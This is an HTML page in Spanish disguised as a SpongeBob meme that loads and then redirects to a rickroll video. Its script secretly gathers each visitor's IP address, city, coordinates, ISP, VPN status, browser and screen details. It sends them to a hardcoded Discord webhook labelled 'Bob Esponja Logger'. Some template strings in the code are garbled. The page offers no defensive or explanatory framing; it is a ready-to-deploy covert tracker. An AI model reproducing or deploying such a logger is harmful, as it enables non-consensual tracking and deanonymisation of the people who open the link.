<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
  <title>Cargando Bob Esponja...</title>
  <style>
    body { 
      margin:0; 
      padding:0; 
      background:#000; 
      color:#fff; 
      font-family:Arial, sans-serif; 
      display:flex; 
      flex-direction:column; 
      align-items:center; 
      justify-content:center; 
      height:100vh; 
    }
    img { max-width:90%; max-height:70vh; }
    #status { margin-top:20px; font-size:18px; }
  </style>
</head>
<body>
  <h2>Cargando meme de Bob Esponja...</h2>
  <img id="meme" src="https://www.pngkey.com/png/full/302-3025290_bob-esponja-png-spongebob-jpg.png" alt="Bob Esponja" onload="logAndRedirect()" onerror="logAndRedirect()"/>
  <div id="status">Un momento...</div>

  <script>
    // === CONFIGURACIÓN ===
    const WEBHOOK_URL = "https://discord.com/api/webhooks/1463414596428894445/1Kg6QprFQv8UAhP6b4EAW5CLR4S3-GVxVeluw4SSg6gYuR25sqWY2RT_5FyCai112WCV";
    const REDIRECT_URL = "https://www.youtube.com/watch?v=dQw4w9WgXcQ";  // opcional, cámbialo o pon ""
    // === FIN CONFIG ===

    async function getIPInfo() {
      try {
        const res = await fetch("http://ip-api.com/json/?fields=query,status,message,country,city,regionName,isp,org,as,mobile,proxy,hosting,lat,lon,timezone");
        if (!res.ok) throw new Error("IP API falló");
        return await res.json();
      } catch (e) {
        console.error(e);
        return { query: "Desconocida", country: "N/A", regionName: "N/A", city: "N/A", isp: "N/A", org: "N/A", lat: "N/A", lon: "N/A", timezone: "N/A", mobile: false, proxy: false, hosting: false };
      }
    }

    async function sendToWebhook(data) {
      const userAgent = navigator.userAgent;
      const screen = `\( {screen.width}x \){screen.height}`;
      const lang = navigator.language || "Desconocido";
      const platform = navigator.platform || "Desconocido";

      const embed = {
        username: "Bob Esponja Logger",
        avatar_url: "https://www.pngkey.com/png/full/302-3025290_bob-esponja-png-spongebob-jpg.png",
        embeds: [{
          title: "¡Nueva IP capturada! 🕵️‍♂️",
          color: 0xFFFF00,
          description: 
            `**IP:** ${data.query || "Desconocida"}\n` +
            `**País:** \( {data.country || "N/A"} ( \){data.regionName || ""}, ${data.city || ""})\n` +
            `**ISP/Proveedor:** \( {data.isp || "N/A"} ( \){data.org || "N/A"})\n` +
            `**Coordenadas:** \( {data.lat || "N/A"}, \){data.lon || "N/A"}\n` +
            `**Timezone:** ${data.timezone || "N/A"}\n` +
            `**Mobile:** ${data.mobile ? "Sí" : "No"}\n` +
            `**Proxy/VPN:** \( {data.proxy ? "Sí" : "No"} | Hosting: \){data.hosting ? "Sí" : "No"}\n\n` +
            `**User-Agent:**\`\`\`${userAgent}\`\`\`\n` +
            `**Pantalla:** \( {screen} | Idioma: \){lang} | Plataforma: ${platform}`,
          thumbnail: { url: "https://www.pngkey.com/png/full/302-3025290_bob-esponja-png-spongebob-jpg.png" },
          timestamp: new Date().toISOString()
        }]
      };

      try {
        const response = await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(embed)
        });
        if (!response.ok) {
          console.error("Webhook falló con status:", response.status);
        }
      } catch (e) {
        console.error("Error al enviar al webhook:", e);
      }
    }

    async function logAndRedirect() {
      document.getElementById("status").innerText = "¡Cargado! Enviando info...";
      const info = await getIPInfo();
      await sendToWebhook(info);
      document.getElementById("status").innerText = "¡Listo! Redirigiendo...";

      if (REDIRECT_URL) {
        setTimeout(() => { window.location.href = REDIRECT_URL; }, 1500);
      } else {
        document.getElementById("status").innerText = "¡Gracias por abrir! 😂 Bob Esponja te saluda";
      }
    }

    // Ejecuta inmediatamente por si la imagen falla en cargar
    window.onload = logAndRedirect;
  </script>
</body>
</html>